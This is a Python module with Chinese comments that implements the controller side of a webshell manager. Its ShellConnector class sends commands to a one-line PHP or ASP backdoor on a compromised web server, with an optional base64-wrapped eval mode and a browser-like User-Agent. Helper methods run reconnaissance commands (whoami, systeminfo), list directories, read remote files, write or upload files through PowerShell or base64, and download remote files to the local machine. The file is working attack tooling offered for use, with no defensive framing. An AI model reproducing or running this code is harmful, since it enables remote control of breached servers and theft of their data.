"""connector.py - 管理端与 WebShell 的 HTTP 通信

向一句话木马发送命令并回读结果。核心是 execute()：
  把命令编码后 POST 到 shell URL 的 c 参数，解析响应。
"""
from __future__ import annotations

import base64
import urllib.parse
import urllib.request
from typing import Dict, Optional, Tuple


class ShellConnector:
    """连接到一个 WebShell 实例。"""

    def __init__(self, url: str, password: str = "c", shell_type: str = "eval",
                 headers: Optional[Dict] = None):
        self.url = url
        self.password = password          # 参数名，默认 'c'
        self.shell_type = shell_type      # eval / system / base64
        self.headers = headers or {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                          "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0",
        }

    def _encode_command(self, cmd: str) -> str:
        """按 shell 类型编码命令。"""
        if self.shell_type == "base64":
            # 服务端是 @eval(base64_decode($_POST['c']))，需把 PHP 代码 base64
            php = f'system("{cmd}");'
            return base64.b64encode(php.encode()).decode()
        # eval / system / asp 等直接传命令
        return cmd

    def execute(self, command: str, timeout: int = 30) -> Tuple[bool, str]:
        """执行单条命令，返回 (成功?, 输出)。"""
        payload = self._encode_command(command)
        data = urllib.parse.urlencode({self.password: payload}).encode()

        req = urllib.request.Request(self.url, data=data, headers=self.headers)
        try:
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                body = resp.read().decode("utf-8", errors="ignore")
                return True, body
        except urllib.error.HTTPError as e:
            return False, f"HTTP {e.code}"
        except Exception as e:  # noqa: BLE001
            return False, str(e)

    def command(self, command: str, timeout: int = 30) -> str:
        """执行命令并返回输出文本（失败返回错误信息）。"""
        ok, out = self.execute(command, timeout)
        return out if ok else f"[!] 执行失败: {out}"

    # ---- 便捷封装 ----
    def whoami(self) -> str:
        return self.command("whoami")

    def sysinfo(self) -> str:
        return self.command("systeminfo 2>&1 | findstr /i \"OS Name OS Version System Model\"")

    def list_dir(self, path: str = ".") -> str:
        return self.command(f'dir "{path}"' if self._is_windows() else f'ls -la "{path}"')

    def _is_windows(self) -> bool:
        # 用 whoami 结果推断；默认按 Windows
        return True

    def read_file(self, remote_path: str) -> str:
        """读取远程文件内容（Windows type / Linux cat）。"""
        return self.command(f'type "{remote_path}" 2>&1')

    def write_file(self, remote_path: str, content: str) -> str:
        """写入远程文件（echo 逐行写入）。"""
        # 用 base64 传输避免转义问题
        b64 = base64.b64encode(content.encode()).decode()
        if self._is_windows():
            return self.command(
                f'powershell -c "[IO.File]::WriteAllBytes(\'{remote_path}\','
                f'[Convert]::FromBase64String(\'{b64}\'))"'
            )
        return self.command(f'echo {b64} | base64 -d > "{remote_path}"')

    def upload(self, local_path: str, remote_path: str) -> str:
        """上传本地文件到远程（读本地 -> base64 -> 写远程）。"""
        with open(local_path, "rb") as f:
            content = f.read()
        b64 = base64.b64encode(content).decode()
        if self._is_windows():
            return self.command(
                f'powershell -c "[IO.File]::WriteAllBytes(\'{remote_path}\','
                f'[Convert]::FromBase64String(\'{b64}\'))"'
            )
        return self.command(f'echo {b64} | base64 -d > "{remote_path}"')

    def download(self, remote_path: str, local_path: str) -> str:
        """下载远程文件到本地。"""
        if self._is_windows():
            b64_cmd = f'powershell -c "[Convert]::ToBase64String([IO.File]::ReadAllBytes(\'{remote_path}\'))"'
        else:
            b64_cmd = f'base64 -w0 "{remote_path}"'
        out = self.command(b64_cmd)
        try:
            data = base64.b64decode(out.strip())
            with open(local_path, "wb") as f:
                f.write(data)
            return f"[+] 已下载到 {local_path}（{len(data)} 字节）"
        except Exception as e:  # noqa: BLE001
            return f"[!] 下载失败: {e}\n原始输出: {out[:200]}"
